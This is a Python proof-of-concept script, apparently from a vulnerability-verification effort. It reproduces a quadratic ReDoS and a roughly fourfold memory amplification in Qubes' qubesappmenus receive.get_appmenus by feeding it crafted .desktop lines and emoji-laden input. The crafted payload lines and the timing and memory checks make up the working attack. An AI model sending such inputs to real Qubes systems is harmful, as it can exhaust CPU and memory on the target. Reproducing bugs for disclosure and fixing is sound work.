import io, sys, time, tracemalloc
import argparse, types

qubesadmin = types.ModuleType("qubesadmin")
qubesadmin.__path__ = []
qubesadmin_exc = types.ModuleType("qubesadmin.exc")
class QubesException(Exception):
    pass
qubesadmin_exc.QubesException = QubesException
qubesadmin.exc = qubesadmin_exc
qubesadmin_tools = types.ModuleType("qubesadmin.tools")
class DummyQubesArgumentParser(argparse.ArgumentParser):
    def __init__(self, *a, **kw):
        super().__init__()
qubesadmin_tools.QubesArgumentParser = DummyQubesArgumentParser
qubesadmin.tools = qubesadmin_tools
qubesadmin_vm = types.ModuleType("qubesadmin.vm")
class QubesVM:
    pass
qubesadmin_vm.QubesVM = QubesVM
qubesadmin.vm = qubesadmin_vm
sys.modules["qubesadmin"] = qubesadmin
sys.modules["qubesadmin.exc"] = qubesadmin_exc
sys.modules["qubesadmin.tools"] = qubesadmin_tools
sys.modules["qubesadmin.vm"] = qubesadmin_vm

qubesimgconverter = types.ModuleType("qubesimgconverter")
sys.modules["qubesimgconverter"] = qubesimgconverter

xdg = types.ModuleType("xdg")
xdg.__path__ = []
xdg_bd = types.ModuleType("xdg.BaseDirectory")
xdg_bd.xdg_data_home = "/tmp"
xdg_bd.xdg_config_home = "/tmp"
xdg.BaseDirectory = xdg_bd
sys.modules["xdg"] = xdg
sys.modules["xdg.BaseDirectory"] = xdg_bd

sys.path.insert(0, "<lanes>/qubeswave/trees/r44/qubes-desktop-linux-common")
from qubesappmenus import receive

def bench_redos(line_len, n_lines):
    unit = "a.desktop"
    reps = line_len // len(unit)
    line = (unit * reps) + "\n"
    payload = line * n_lines
    old_stdin = sys.stdin
    sys.stdin = io.StringIO(payload)
    t0 = time.perf_counter()
    res = receive.get_appmenus(None)
    dt = time.perf_counter() - t0
    sys.stdin = old_stdin
    assert res == {}
    return len(line.strip()), dt, (dt / n_lines) * 1000.0

print("=== PART A: Quadratic O(N^2) ReDoS in pinned r44 qubesappmenus.receive.get_appmenus(None) ===")
old_stdin = sys.stdin
sys.stdin = io.StringIO("".join(f"app{i}.desktop:Name=App{i}\n" for i in range(100)))
t0 = time.perf_counter()
res_ctrl = receive.get_appmenus(None)
dt_ctrl = (time.perf_counter() - t0) * 1000.0
sys.stdin = old_stdin
print(f"Control (100 valid lines): parsed={len(res_ctrl)} total={dt_ctrl:.3f}ms ({dt_ctrl/100:.4f} ms/line)")

timings = []
for target_len, n_lines in [(252, 40), (504, 40), (1017, 40)]:
    actual_len, dt, ms_per_line = bench_redos(target_len, n_lines)
    timings.append((actual_len, ms_per_line))
    extrap_99999 = (ms_per_line / 1000.0) * 99999.0
    print(f"ReDoS len={actual_len} x{n_lines} lines: total={dt:.3f}s | {ms_per_line:.3f} ms/line | 99999-line single-call est={extrap_99999:.1f}s ({extrap_99999/60:.1f} min)")

ratio1 = timings[1][1] / timings[0][1]
ratio2 = timings[2][1] / timings[1][1]
print(f"Quadratic scaling ratios (2x len -> ~4x time): 504/252={ratio1:.2f}x, 1017/504={ratio2:.2f}x")
assert ratio1 > 3.2 and ratio2 > 3.2 and timings[2][1] > 5.0

print("\n=== PART B: 4x UCS-4 RAM amplification via UTF-8 sys.stdin.readline(1024) ===")
n_mem = 10000
ascii_line = "a.desktop:#" + ("A" * 1004) + "\n"
ucs4_line = "\U0001f600a.desktop:#" + ("A" * 1003) + "\n"
print(f"Wire bytes/line: ascii={len(ascii_line.encode('utf-8'))}, ucs4={len(ucs4_line.encode('utf-8'))}")
print(f"CPython sys.getsizeof(str): ascii={sys.getsizeof(ascii_line.strip())} B, ucs4={sys.getsizeof(ucs4_line.strip())} B (ratio={sys.getsizeof(ucs4_line.strip())/sys.getsizeof(ascii_line.strip()):.2f}x)")

def measure_peak_ram(line_str, count):
    raw_bytes = (line_str * count).encode("utf-8")
    old = sys.stdin
    stream = io.TextIOWrapper(io.BytesIO(raw_bytes), encoding="utf-8")
    tracemalloc.start()
    tracemalloc.reset_peak()
    sys.stdin = stream
    receive.get_appmenus(None)
    _, peak = tracemalloc.get_traced_memory()
    tracemalloc.stop()
    sys.stdin = old
    return peak

peak_ascii = measure_peak_ram(ascii_line, n_mem)
peak_ucs4 = measure_peak_ram(ucs4_line, n_mem)
extrap_ucs4_mib = (sys.getsizeof(ucs4_line.strip()) * 99999) / (1024 * 1024)
print(f"tracemalloc peak for {n_mem} lines in get_appmenus(None): ascii={peak_ascii/(1024*1024):.2f} MiB, ucs4={peak_ucs4/(1024*1024):.2f} MiB (ratio={peak_ucs4/peak_ascii:.2f}x)")
print(f"99999-line list-only UCS-4 memory footprint: {extrap_ucs4_mib:.1f} MiB (vs ~97 MiB wire bytes)")
assert peak_ucs4 / peak_ascii > 3.0 and extrap_ucs4_mib > 380.0
print("VERDICT_0162_01: REPRODUCED (O(N^2) ReDoS scaling ~4x per 2x length and ~4x UCS-4 RAM amplification directly in pinned r44 get_appmenus(None))")
